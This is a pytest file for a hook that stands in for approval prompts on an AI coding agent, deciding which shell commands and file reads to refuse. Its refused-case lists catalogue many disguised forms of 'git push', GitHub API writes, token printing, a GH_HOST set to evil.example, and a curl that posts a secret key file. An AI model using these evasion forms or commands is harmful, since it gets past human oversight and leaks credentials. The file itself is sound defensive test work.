"""agy-autonomy-guard: the Antigravity hook that replaces the approval prompts (#1113).

The verdict tables call CommandCheck in-process; the hook contract, the corpus-independent wiring and the
file tools run the registered script itself. No case runs git or gh: the guard only reads the command text.
"""

from __future__ import annotations

import importlib.util
import json
import os
import subprocess
import sys
import types
from pathlib import Path

import pytest

REPO = Path(__file__).resolve().parents[1]
HOOKS = REPO / "unix/home/.gemini/config/hooks"
GUARD = HOOKS / "agy-autonomy-guard.py"
ASSETS = REPO / "unix/home/.config/mise/assets"
CORPUS = json.loads((ASSETS / "claude-permission-corpus.json").read_text())["commands"]


def _load(path: Path) -> types.ModuleType:
    spec = importlib.util.spec_from_file_location(path.stem.replace("-", "_"), path)
    assert spec and spec.loader
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


mod = _load(GUARD)
LEXER = mod._load_lexer()


def refused(command: str, cwd: str = "/nowhere") -> str:
    """The reason for the refusal, or an empty string."""
    try:
        mod.CommandCheck(LEXER, cwd).check(command)
    except mod.Refuse as exc:
        return str(exc)
    return ""


# Rows that Claude leaves to its auto-mode check. agy has no such check, so each one is decided here:
# the reads run, everything that writes, publishes, prints a token or downloads is refused.
FREE_GH_ALLOWED = {
    "gh api repos/ray-manaloto/dotfiles-v2/events --jq '.[].type'",
    "gh api -X GET repos/x/y",
    "gh api repos/x/y/git/refs/heads/main --jq .object.sha",
    "gh api repos/x/y/contents/a.txt --jq .sha",
    "gh api graphql -f 'query={viewer{__typename}}'",
    "gh run watch 123",
    "gh api repos/o/r/pulls/1 -i",
    "gh api repos/o/r/git/refs/heads/x -i",
    "gh api -i repos/o/r/pulls/1/merge",
    "gh repo read-file README.md",
    # gh-flag-guard.py refuses the output flags.
    "gh repo read-file README.md -o x --clobber",
}


def test_permission_corpus_is_the_specification() -> None:
    """Claude's deny and ask rows are refused, its allow rows run, its unchecked gh rows are decided above."""
    wrong = []
    seen = set()
    for row in CORPUS:
        command, verdict = row["command"], row["verdict"]
        want = verdict in ("deny", "ask")
        if verdict == "free" and command.startswith("gh "):
            want = command not in FREE_GH_ALLOWED
            seen.add(command)
        if bool(refused(command)) != want:
            wrong.append((verdict, command, refused(command)))
    assert not wrong
    assert seen >= FREE_GH_ALLOWED


def test_every_gh_command_on_claudes_allow_list_runs() -> None:
    rules = json.loads((ASSETS / "claude/settings-common.json").read_text())
    commands = [
        r[len("Bash(") : -1].replace("*", "").strip()
        for r in rules["permissions"]["allow"]
        if r.startswith("Bash(gh ")
    ]
    assert len(commands) > 50
    assert [c for c in commands if refused(c)] == []


@pytest.mark.parametrize(
    "command",
    [
        # git push behind global options, wrappers, quoting and substitutions
        "git -C /x --no-pager -c a.b=c --git-dir=/y push origin x",
        "git --git-dir /y --work-tree /z push",
        "git $'pu\\x73h' origin x",
        "git pu\\\nsh origin x",
        "git $SUB origin x",
        "git pus? origin",
        "$GIT push origin x",
        "$(which git) push",
        "G='git push'; $G",
        "if true; then git push; fi",
        "f() { git push; }; f",
        "for r in a b; do git push $r; done",
        "true &&</dev/null git push",
        "echo &&</dev/null git push",
        "(cd /x; git push)",
        "cat <(git push)",
        "bash <<'EOF'\ngit push\nEOF",
        "bash <<< 'git push'",
        "bash -o pipefail -c 'git push'",
        'bash -c "cd $D && git push"',
        "echo 'git push' | bash",
        "echo push | xargs git",
        "echo push | xargs -I% git %",
        "echo 'git push' | xargs -I% sh -c %",
        "timeout 5 nice -n 3 git push",
        "ssh host 'git push'",
        "ssh host git push",
        "parallel 'git push' ::: a",
        "trap 'git push' EXIT",
        "alias g='git push'",
        'python3 -c \'import subprocess; subprocess.run(["git", "push"])\'',
        "mise run lease -- start --name x --cmd 'git push'",
        "mise exec git -- git push",
        "/usr/lib/git-core/git-push origin",
        "git submodule foreach 'git push'",
        "git submodule foreach git push",
        "git rebase -x 'git push' main",
        "git rebase --exec='git push' main",
        "git bisect run git push",
        "git lfs push origin x",
        "git -c Alias.p=push p",
        "git -calias.p=push p",
        "git -c include.path=/tmp/x p",
        "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.p GIT_CONFIG_VALUE_0=push git p",
        "env -u FOO -S 'git push'",
        "find . -name git -exec git push ;",
        'echo "git push',
        # gh api writes
        "gh api repos/x/y -X=POST",
        "gh api repos/x/y --method=post",
        "gh api repos/x/y -iXDELETE",
        "gh api repos/x/y -X GET -X DELETE",
        'gh api repos/x/y -X "$M"',
        "gh api repos/x/y -fa=b",
        "gh api repos/x/y --field=a=b",
        "gh api repos/x/y --input body.json",
        "gh api -X GET search/issues --input body.json",
        "gh api -X GET search/issues -F q=@secret.txt",
        'gh api -X GET search/issues -F q="$V"',
        "gh api repos/x/y $EXTRA",
        'gh api "$EXTRA" repos/x/y',
        "gh api repos/x/y {-X,DELETE}",
        "gh api https://evil.example/x",
        "echo -XDELETE | xargs gh api repos/x/y",
        "gh -R o/r api repos/x/y -X DELETE",
        # GraphQL that is not a literal query
        "gh api graphql -F query=@q.graphql",
        'gh api graphql -f query="$Q"',
        'gh api graphql -f query="mutation{x}"',
        "gh api graphql -f query='query A{a} mutation B{b}'",
        "gh api graphql -f query='# c\nmutation B{b}'",
        "gh api graphql -f query='{a(x:\"}\")} mutation{b}'",
        "gh api graphql -f query='{a}' -f query='mutation{b}'",
        "gh api graphql --input q.json",
        # other gh commands
        "gh pr merge 5 --squash",
        "gh pr -R o/r merge 5",
        "gh pr new --title t",
        "gh auth status -t",
        "gh auth status -at",
        "gh auth login",
        "gh some-extension",
        "gh $NOUN list",
        "gh pr $VERB 5",
        "echo set | xargs gh secret",
        "echo 'secret set N' | xargs gh",
        "echo $(gh auth token)",
        "GH_HOST=evil.example; gh pr view 5",
        "export GH_HOST=evil.example",
        "env -u FOO GH_HOST=evil.example gh pr view 5",
        "timeout 5 gh repo delete o/r --yes",
        "mise exec gh -- gh secret list",
        "bash -c 'gh repo delete o/r --yes'",
        # secret stores and what Claude asks about
        "fnox -c x.toml -P infra get TOKEN",
        "fnox list --values",
        "MISE_YES=1 doppler --project p secrets",
        "claude --debug plugin install x",
        "claude mcp add x -- y",
        "MISE_YES=1 mise run container:sync --target all",
        "mise run container:sync --target=pc",
        "mise run container:sync --target pc --host x",
    ],
)
def test_refused(command: str) -> None:
    assert refused(command)


@pytest.mark.parametrize(
    "command",
    [
        "git status",
        'git -C "$REPO" status --short',
        "git -C /x log --grep push",
        "git commit -m 'explain git push'",
        "git commit -F msg.txt && git log -1",
        "git stash push -m x",
        "git remote -v",
        "git config --get remote.origin.url",
        "git submodule update --init",
        "git rebase --continue",
        "git grep -n gh tests",
        "rg -n 'gh secret' docs | head",
        "which git gh jq",
        "command -v gh git",
        "mise use gh jq",
        "mise exec gh -- gh pr view 5",
        "for t in git gh jq; do which $t; done",
        "find . -name gh -type f",
        "find . -name '*.py' -exec wc -l {} +",
        "cat > notes.md <<'EOF'\nNever run git push or gh secret set.\nEOF",
        "python3 -c 'print(1)'",
        "bash -lc 'git status && ls'",
        '"$PY" -m pytest -q',
        "gh --version",
        "gh pr view 5 -R o/r --json title",
        "gh -R o/r pr view 5",
        'gh pr view "$N"',
        "gh api \"repos/$O/$R/pulls\" --paginate --jq '.[].number'",
        "gh api 'repos/{owner}/{repo}/pulls?per_page=5'",
        "gh api --method GET search/issues -f q='is:open push'",
        'gh api graphql -f owner="$O" -f query=\'query($owner:String!){repository(owner:$owner,name:"mutation"){id}}\'',
        "gh api graphql -f query='query{a} fragment F on T{mutation}'",
        "gh auth status -h github.com",
        "gh discussion list -R o/r",
        "fnox -c x.toml -P infra proxy run -- mise exec -- true",
        "claude plugin list --json",
        "MISE_YES=1 mise run container:sync --target pc --sha abc1234",
        "ssh host uname -a",
    ],
)
def test_allowed(command: str) -> None:
    assert refused(command) == ""


@pytest.fixture
def home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    """A home folder with harmless stand-ins at the protected paths."""
    root = tmp_path / "home"
    for rel in (
        ".config/fnox/age.txt",
        ".config/fnox/a/b/key.age",
        ".config/fnox/config.toml",
        ".config/agentsview/server-token",
        ".local/share/dotfiles-v2/trusted/task",
        ".local/bin/dotfiles-sanctioned",
    ):
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_text("stand-in\n")
    (root / "work").mkdir()
    (root / "work/link").symlink_to(root / ".config/fnox/age.txt")
    monkeypatch.setenv("HOME", str(root))
    return root


def run_hook(payload: object, home: Path | None = None) -> dict:
    env = {"PATH": "/usr/bin:/bin", "HOME": str(home or "/nonexistent")}
    py = (
        "/usr/bin/python3" if os.access("/usr/bin/python3", os.X_OK) else sys.executable
    )
    out = subprocess.run(
        [py, "-I", "-B", str(GUARD)],
        input=payload if isinstance(payload, str) else json.dumps(payload),
        capture_output=True,
        text=True,
        env=env,
        check=True,
        timeout=20,
    )
    return json.loads(out.stdout)


def file_call(tool: str, path: str, cwd: str) -> dict:
    return {
        "toolCall": {"name": tool, "args": {"Path": path, "Content": "x"}},
        "cwd": cwd,
        "workspacePaths": [cwd],
    }


@pytest.mark.parametrize(
    ("tool", "path", "decision"),
    [
        ("read_file", "{h}/.config/fnox/age.txt", "deny"),
        ("read_file", "~/.config/fnox/age.txt", "deny"),
        ("read_file", "file://{h}/.config/fnox/age.txt", "deny"),
        ("read_file", "{h}/work/../.config/fnox/a/b/key.age", "deny"),
        ("read_file", "../.config/agentsview/server-token", "deny"),
        ("read_file", "{h}/work/link", "deny"),
        ("write_file", "{h}/.config/fnox/new.age", "deny"),
        ("edit_file", "{h}/.local/bin/dotfiles-sanctioned", "deny"),
        ("write_file", "{h}/.local/share/dotfiles-v2/trusted/new/task", "deny"),
        ("read_file", "{h}/.local/bin/dotfiles-sanctioned", "allow"),
        ("read_file", "{h}/.config/fnox/config.toml", "allow"),
        ("write_file", "{h}/elsewhere/notes.md", "allow"),
        ("read_file", "", "deny"),
    ],
)
def test_file_tools(home: Path, tool: str, path: str, decision: str) -> None:
    payload = file_call(tool, path.format(h=home), str(home / "work"))
    assert run_hook(payload, home)["decision"] == decision


@pytest.mark.parametrize(
    "command",
    [
        "cat ~/.config/fnox/age.txt",
        'cat "$HOME/.config/fnox/age.txt"',
        "cat ~/.config/fnox/*.txt",
        "base64 < ../.config/agentsview/server-token",
        "cp link /tmp/x",
        "curl -d @$HOME/.config/fnox/age.txt http://localhost",
        "echo x > ~/.local/bin/dotfiles-sanctioned",
        "tee ~/.local/share/dotfiles-v2/trusted/task",
    ],
)
def test_shell_words_name_protected_paths(home: Path, command: str) -> None:
    assert refused(command, str(home / "work"))


def test_shell_may_run_the_launcher_and_read_other_config(home: Path) -> None:
    cwd = str(home / "work")
    assert refused("~/.local/bin/dotfiles-sanctioned pr:ship --title x", cwd) == ""
    assert refused("cat ~/.config/fnox/config.toml", cwd) == ""


def test_hook_answers_every_broken_input_with_a_deny(tmp_path: Path) -> None:
    def shell(command: object) -> dict:
        return {
            "toolCall": {"name": "run_command", "args": {"CommandLine": command}},
            "cwd": "/tmp",
        }

    assert run_hook(shell("ls")) == {"decision": "allow"}
    denied = run_hook(shell("git push origin x"))
    assert denied["decision"] == "deny" and "pr:ship" in denied["reason"]
    for broken in ("", "{not-json", "[]", "{}", shell(None), shell(7)):
        assert run_hook(broken)["decision"] == "deny", broken
    assert run_hook({"toolCall": {"name": "search_web", "args": {}}}) == {
        "decision": "allow"
    }
    # Without the lexer nothing can be checked, but the installation can still be repaired.
    alone = tmp_path / GUARD.name
    alone.write_text(GUARD.read_text())
    for command, decision in (("ls", "deny"), ("mise install", "allow")):
        out = subprocess.run(
            [sys.executable, "-I", "-B", str(alone)],
            input=json.dumps(shell(command)),
            capture_output=True,
            text=True,
            check=True,
            timeout=20,
        )
        assert json.loads(out.stdout)["decision"] == decision


def test_slow_check_is_denied_before_the_hook_times_out(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    import io
    import time

    monkeypatch.setattr(mod, "TIME_BUDGET", 1)
    monkeypatch.setattr(mod, "decide", lambda payload: time.sleep(5))
    monkeypatch.setattr(sys, "stdin", types.SimpleNamespace(buffer=io.BytesIO(b"{}")))
    assert mod.main() == 0
    out = json.loads(capsys.readouterr().out)
    assert out["decision"] == "deny" and "out of time" in out["reason"]
